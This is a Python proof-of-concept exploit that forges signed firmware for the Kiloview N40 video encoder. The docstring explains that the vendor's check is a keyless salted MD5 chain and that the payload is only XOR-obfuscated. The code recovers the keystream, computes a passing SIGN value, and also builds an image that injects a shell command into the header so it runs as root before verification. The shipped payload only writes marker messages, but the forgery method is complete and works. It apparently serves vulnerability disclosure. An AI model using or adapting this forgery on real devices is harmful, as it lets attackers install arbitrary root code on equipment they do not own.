#!/usr/bin/env python3
"""PoC (harmless marker payload) — forge KILOFIRM "wukong" firmware images for Kiloview N40 (B06-11).

The vendor updater (initramfs /usr/bin/process-firmware) "verifies" an image by comparing the
header field SIGN with `kilofirm --match=wukong --sign` run over the payload.  That value is a
keyless iterated MD5 chain with the fixed public salt "KiloViewFirmWare" (reproduced offline):
    d = "KiloViewFirmWare"
    for each 0x20000-byte chunk c of the payload:  d = MD5(d || c)
    SIGN = hex(d)
and the payload is only obfuscated with a 256-byte periodic XOR keystream that is recoverable
from the zero padding at the end of any vendor image.  So anybody can build an image that
passes the check.  This script does exactly that, offline, with the Python standard library.

usage: forge_firmware.py <original_firmware.bin> <out_dir>
writes <out_dir>/c_forged.bin             valid SIGN, payload = tar with a marker update.sh
       <out_dir>/a_wrong_sign.bin         same payload, SIGN deliberately wrong (control)
       <out_dir>/b_header_injection.bin   wrong SIGN + one shell line inside the header
The marker update.sh only prints to /dev/console and touches /tmp/FORGED_FIRMWARE_EXECUTED.
"""
import hashlib
import io
import os
import sys
import tarfile

SALT = b"KiloViewFirmWare"
END = b"#>>END-FIRMWARE-CHECK<<\n"

UPDATE_SH = b"""#!/bin/sh
echo "[FORGED-UPDATE.SH] attacker-supplied update.sh is running as root (uid=$(id -u))" > /dev/console
echo "[FORGED-UPDATE.SH] args: $*" > /dev/console
echo "[FORGED-UPDATE.SH] on a device this script would now overwrite rootfs/boot and flashcp BOOT.BIN to /dev/mtd0" > /dev/console
echo forged > /tmp/FORGED_FIRMWARE_EXECUTED
exit 0
"""

INJECT_LINE = 'echo "[HEADER-INJECTION] header line executed by process-firmware as uid=$(id -u), before any signature check" > /dev/console; echo injected > /tmp/HEADER_INJECTION_PROOF'


def recover_keystream(data):
    """256-byte periodic XOR keystream, taken from the zero padding at the end of the tar payload."""
    payload = data[data.index(END) + len(END):]
    n = len(payload)
    for off in range(n - 0x4000, n - 768):
        if payload[off:off + 256] == payload[off + 256:off + 512] == payload[off + 512:off + 768]:
            key = payload[off:off + 256]
            for rot in range(256):
                ks = key[rot:] + key[:rot]
                if bytes(payload[i] ^ ks[i % 256] for i in range(13)) == b"rootfs.tar.gz":
                    return ks
    raise SystemExit("keystream not found")


def build_tar(update_sh):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w", format=tarfile.GNU_FORMAT) as tf:
        ti = tarfile.TarInfo("update.sh")
        ti.size, ti.mode, ti.mtime = len(update_sh), 0o755, 0
        tf.addfile(ti, io.BytesIO(update_sh))
    raw = buf.getvalue()
    return raw + b"\x00" * ((-len(raw)) % 256)


CHUNK = 0x20000


def kilo_sign(payload):
    """kilofirm --match=wukong --sign: d = salt; d = MD5(d || chunk) for every 0x20000-byte chunk."""
    d = SALT
    for off in range(0, len(payload), CHUNK):
        d = hashlib.md5(d + payload[off:off + CHUNK]).digest()
    return d.hex()


def make_header(orig_header, sign, checksum, inject=None):
    out = []
    for ln in orig_header.decode().split("\n"):
        if ln.startswith("SIGN="):
            ln = 'SIGN="%s"' % sign
        elif ln.startswith("CHECKSUM="):
            ln = 'CHECKSUM="%s"' % checksum
        out.append(ln)
        if inject and ln.startswith("REBOOT_REQ="):
            out.append(inject)
    return "\n".join(out).encode()


def main():
    fw, out_dir = sys.argv[1], sys.argv[2]
    data = open(fw, "rb").read()
    end = data.index(END) + len(END)
    orig_header = data[:end]
    ks = recover_keystream(data)
    plain = build_tar(UPDATE_SH)
    payload = bytes(b ^ ks[i % 256] for i, b in enumerate(plain))
    good_sign = kilo_sign(payload)
    checksum = hashlib.md5(payload).hexdigest()
    wrong = "0" * 32
    os.makedirs(out_dir, exist_ok=True)
    for name, sign, inject in (("c_forged.bin", good_sign, None),
                               ("a_wrong_sign.bin", wrong, None),
                               ("b_header_injection.bin", wrong, INJECT_LINE)):
        hdr = make_header(orig_header, sign, checksum, inject)
        with open(os.path.join(out_dir, name), "wb") as f:
            f.write(hdr + payload)
        print("%-26s %6d bytes  SIGN=%s" % (name, len(hdr) + len(payload), sign))
    print("payload_sha256", hashlib.sha256(payload).hexdigest())
    print("forged SIGN = kilo_sign(payload) =", good_sign)


if __name__ == "__main__":
    main()
